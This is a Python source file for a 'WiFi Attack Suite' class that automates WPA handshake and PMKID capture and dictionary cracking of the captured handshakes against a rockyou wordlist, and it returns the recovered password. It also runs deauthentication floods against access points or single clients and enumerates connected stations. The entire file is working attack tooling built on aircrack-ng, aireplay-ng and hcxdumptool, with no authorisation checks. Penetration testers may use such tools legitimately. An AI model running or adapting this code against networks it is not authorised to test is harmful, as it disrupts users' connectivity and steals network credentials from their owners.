#!/usr/bin/env python3
"""
NetPet WiFi Attack Suite
Handshake capture, cracking, deauth, client enumeration
"""

import subprocess
import shutil
import os
import re
from typing import Dict, List, Optional
from datetime import datetime
import json


class WiFiAttacker:
    """WiFi penetration testing tools"""

    def __init__(self, interface: str = None):
        # Auto-detect best interface if not specified
        if interface is None:
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()
            interface = manager.get_best_adapter()
            if interface:
                # Bring up the interface
                manager.bring_up_interface(interface)

        self.interface = interface or "wlan0"
        self.capture_dir = "/opt/netpet/data/captures"
        os.makedirs(self.capture_dir, exist_ok=True)
        self.available_tools = self._detect_tools()
    
    def _detect_tools(self) -> Dict[str, bool]:
        """Detect which WiFi tools are available"""
        return {
            'aircrack-ng': shutil.which('aircrack-ng') is not None,
            'airodump-ng': shutil.which('airodump-ng') is not None,
            'aireplay-ng': shutil.which('aireplay-ng') is not None,
            'airmon-ng': shutil.which('airmon-ng') is not None,
            'hcxdumptool': shutil.which('hcxdumptool') is not None,
            'hcxpcapngtool': shutil.which('hcxpcapngtool') is not None,
        }

    def enable_monitor_mode(self) -> Dict:
        """Enable monitor mode on WiFi adapter"""
        try:
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()

            # Try to enable monitor mode
            monitor_interface = manager.enable_monitor_mode(self.interface)

            if monitor_interface:
                return {
                    'success': True,
                    'interface': monitor_interface,
                    'message': f'Monitor mode enabled on {monitor_interface}'
                }
            else:
                return {
                    'success': False,
                    'error': 'Failed to enable monitor mode'
                }
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def disable_monitor_mode(self) -> Dict:
        """Disable monitor mode and return to managed mode"""
        try:
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()

            # Disable monitor mode
            manager.disable_monitor_mode(self.interface)
            manager.ensure_managed_mode()

            return {
                'success': True,
                'message': 'Monitor mode disabled, returned to managed mode'
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def capture_pmkid(
        self,
        bssid: str,
        duration: int = 120
    ) -> Dict:
        """
        Capture PMKID from target AP (clientless attack)
        Requires hcxdumptool and hcxpcapngtool
        """
        try:
            if not self.available_tools['hcxdumptool']:
                return {
                    'success': False,
                    'error': 'hcxdumptool not installed. Install with: apt install hcxdumptool hcxtools'
                }

            # Enable monitor mode
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()
            monitor_interface = manager.enable_monitor_mode(self.interface)

            if not monitor_interface:
                return {'success': False, 'error': 'Failed to enable monitor mode'}

            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            capture_file = f"{self.capture_dir}/pmkid_{bssid.replace(':', '')}_{timestamp}.pcapng"

            # Run hcxdumptool to capture PMKID
            cmd = [
                'timeout', str(duration),
                'hcxdumptool',
                '-i', monitor_interface,
                '-o', capture_file,
                '--enable_status=1',
                '--filterlist_ap', bssid,
                '--filtermode=2'  # Only capture from specified BSSID
            ]

            process = subprocess.run(
                cmd,
                capture_output=True,
                text=True
            )

            # Disable monitor mode
            manager.disable_monitor_mode(monitor_interface)
            manager.ensure_managed_mode()

            # Check if PMKID was captured
            if os.path.exists(capture_file):
                # Convert to hashcat format
                hash_file = capture_file.replace('.pcapng', '.hc22000')
                convert_cmd = ['hcxpcapngtool', '-o', hash_file, capture_file]

                convert_result = subprocess.run(
                    convert_cmd,
                    capture_output=True,
                    text=True
                )

                # Check if hash file has content
                if os.path.exists(hash_file) and os.path.getsize(hash_file) > 0:
                    return {
                        'success': True,
                        'pmkid_captured': True,
                        'capture_file': capture_file,
                        'hash_file': hash_file,
                        'bssid': bssid,
                        'duration': duration,
                        'timestamp': datetime.now().isoformat()
                    }
                else:
                    return {
                        'success': True,
                        'pmkid_captured': False,
                        'capture_file': capture_file,
                        'error': 'No PMKID found in capture'
                    }
            else:
                return {'success': False, 'error': 'No capture file created'}

        except Exception as e:
            # Make sure to disable monitor mode on error
            try:
                from core.wifi_adapter_manager import WiFiAdapterManager
                manager = WiFiAdapterManager()
                manager.disable_monitor_mode(self.interface)
                manager.ensure_managed_mode()
            except:
                pass

            return {'success': False, 'error': str(e)}
    
    def scan_networks(self) -> Dict:
        """Scan for WiFi networks with detailed info"""
        try:
            # Ensure we're in managed mode (not monitor)
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()
            manager.ensure_managed_mode()

            # Get best adapter for scanning
            interface = manager.get_best_adapter(prefer_monitor=False)
            if not interface:
                return {'success': False, 'error': 'No WiFi adapter available', 'networks': []}

            # Use iwlist for quick scan
            result = subprocess.run(
                ['iwlist', interface, 'scan'],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            networks = []
            current_network = {}
            
            for line in result.stdout.split('\n'):
                line = line.strip()
                
                if 'Cell' in line and 'Address:' in line:
                    if current_network:
                        networks.append(current_network)
                    current_network = {'bssid': line.split('Address: ')[1]}
                
                elif 'ESSID:' in line:
                    essid = line.split('ESSID:')[1].strip('"')
                    current_network['ssid'] = essid
                
                elif 'Channel:' in line:
                    current_network['channel'] = line.split('Channel:')[1].strip()
                
                elif 'Quality=' in line:
                    quality = line.split('Quality=')[1].split()[0]
                    current_network['signal'] = quality
                
                elif 'Encryption key:' in line:
                    current_network['encrypted'] = 'on' in line.lower()
                
                elif 'IE: IEEE 802.11i/WPA2' in line:
                    current_network['encryption'] = 'WPA2'
                elif 'IE: WPA' in line and 'encryption' not in current_network:
                    current_network['encryption'] = 'WPA'
            
            if current_network:
                networks.append(current_network)
            
            return {
                'success': True,
                'networks': networks,
                'count': len(networks),
                'timestamp': datetime.now().isoformat()
            }
            
        except Exception as e:
            return {'success': False, 'error': str(e), 'networks': []}
    
    def capture_handshake(
        self,
        ssid: str,
        bssid: str,
        channel: str,
        duration: int = 60
    ) -> Dict:
        """Capture WPA handshake"""
        try:
            if not self.available_tools['airodump-ng']:
                return {'success': False, 'error': 'airodump-ng not available'}
            
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            capture_file = f"{self.capture_dir}/handshake_{ssid}_{timestamp}"
            
            # Start airodump-ng
            cmd = [
                'airodump-ng',
                '--bssid', bssid,
                '--channel', channel,
                '--write', capture_file,
                '--output-format', 'pcap',
                self.interface
            ]
            
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )
            
            # Wait for duration
            import time
            time.sleep(duration)
            process.terminate()
            
            # Check if handshake was captured
            cap_file = f"{capture_file}-01.cap"
            if os.path.exists(cap_file):
                # Verify handshake with aircrack-ng
                verify = subprocess.run(
                    ['aircrack-ng', cap_file],
                    capture_output=True,
                    text=True,
                    timeout=10
                )
                
                has_handshake = 'handshake' in verify.stdout.lower()
                
                return {
                    'success': True,
                    'handshake_captured': has_handshake,
                    'capture_file': cap_file,
                    'ssid': ssid,
                    'bssid': bssid,
                    'duration': duration,
                    'timestamp': datetime.now().isoformat()
                }
            else:
                return {'success': False, 'error': 'No capture file created'}
            
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def crack_handshake(
        self,
        capture_file: str,
        wordlist: str = "/opt/netpet/data/wordlists/rockyou.txt"
    ) -> Dict:
        """Crack WPA handshake using wordlist"""
        try:
            if not self.available_tools['aircrack-ng']:
                return {'success': False, 'error': 'aircrack-ng not available'}

            if not os.path.exists(capture_file):
                return {'success': False, 'error': 'Capture file not found'}

            if not os.path.exists(wordlist):
                return {'success': False, 'error': 'Wordlist not found'}

            start_time = datetime.now()

            result = subprocess.run(
                ['aircrack-ng', '-w', wordlist, capture_file],
                capture_output=True,
                text=True,
                timeout=3600  # 1 hour max
            )

            duration = (datetime.now() - start_time).total_seconds()

            # Parse output for password
            password = None
            for line in result.stdout.split('\n'):
                if 'KEY FOUND!' in line:
                    # Extract password from line like "KEY FOUND! [ password123 ]"
                    match = re.search(r'\[\s*(.+?)\s*\]', line)
                    if match:
                        password = match.group(1)
                        break

            return {
                'success': password is not None,
                'password': password,
                'duration': f"{duration:.1f}s",
                'wordlist': wordlist,
                'timestamp': datetime.now().isoformat()
            }

        except subprocess.TimeoutExpired:
            return {'success': False, 'error': 'Cracking timeout (1 hour)'}
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def deauth_attack(
        self,
        bssid: str,
        client_mac: Optional[str] = None,
        count: int = 10
    ) -> Dict:
        """Perform deauth attack"""
        monitor_interface = None
        try:
            if not self.available_tools['aireplay-ng']:
                return {'success': False, 'error': 'aireplay-ng not available'}

            # Enable monitor mode
            from core.wifi_adapter_manager import WiFiAdapterManager
            manager = WiFiAdapterManager()

            # Get best adapter
            interface = manager.get_best_adapter(prefer_monitor=False)
            if not interface:
                return {'success': False, 'error': 'No WiFi adapter available'}

            # Enable monitor mode
            monitor_interface = manager.enable_monitor_mode(interface)
            if not monitor_interface:
                return {'success': False, 'error': 'Failed to enable monitor mode'}

            cmd = ['aireplay-ng', '--deauth', str(count), '-a', bssid]

            if client_mac:
                cmd.extend(['-c', client_mac])

            cmd.append(monitor_interface)

            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=30
            )

            success = result.returncode == 0

            return {
                'success': success,
                'bssid': bssid,
                'client': client_mac or 'broadcast',
                'packets_sent': count,
                'error': result.stderr if not success else None,
                'timestamp': datetime.now().isoformat()
            }

        except Exception as e:
            return {'success': False, 'error': str(e)}
        finally:
            # Disable monitor mode after attack
            if monitor_interface:
                try:
                    from core.wifi_adapter_manager import WiFiAdapterManager
                    manager = WiFiAdapterManager()
                    manager.disable_monitor_mode(monitor_interface)
                    manager.ensure_managed_mode()
                except:
                    pass

    def list_clients(self, bssid: str, duration: int = 30) -> Dict:
        """List clients connected to AP"""
        try:
            if not self.available_tools['airodump-ng']:
                return {'success': False, 'error': 'airodump-ng not available'}

            result = subprocess.run(
                ['airodump-ng', '--bssid', bssid, self.interface],
                capture_output=True,
                text=True,
                timeout=duration
            )

            clients = []
            in_station_section = False

            for line in result.stdout.split('\n'):
                if 'STATION' in line:
                    in_station_section = True
                    continue

                if in_station_section and line.strip():
                    parts = line.split()
                    if len(parts) >= 2 and ':' in parts[0]:
                        clients.append({
                            'mac': parts[0],
                            'power': parts[1] if len(parts) > 1 else 'unknown'
                        })

            return {
                'success': True,
                'bssid': bssid,
                'clients': clients,
                'count': len(clients),
                'timestamp': datetime.now().isoformat()
            }

        except Exception as e:
            return {'success': False, 'error': str(e)}

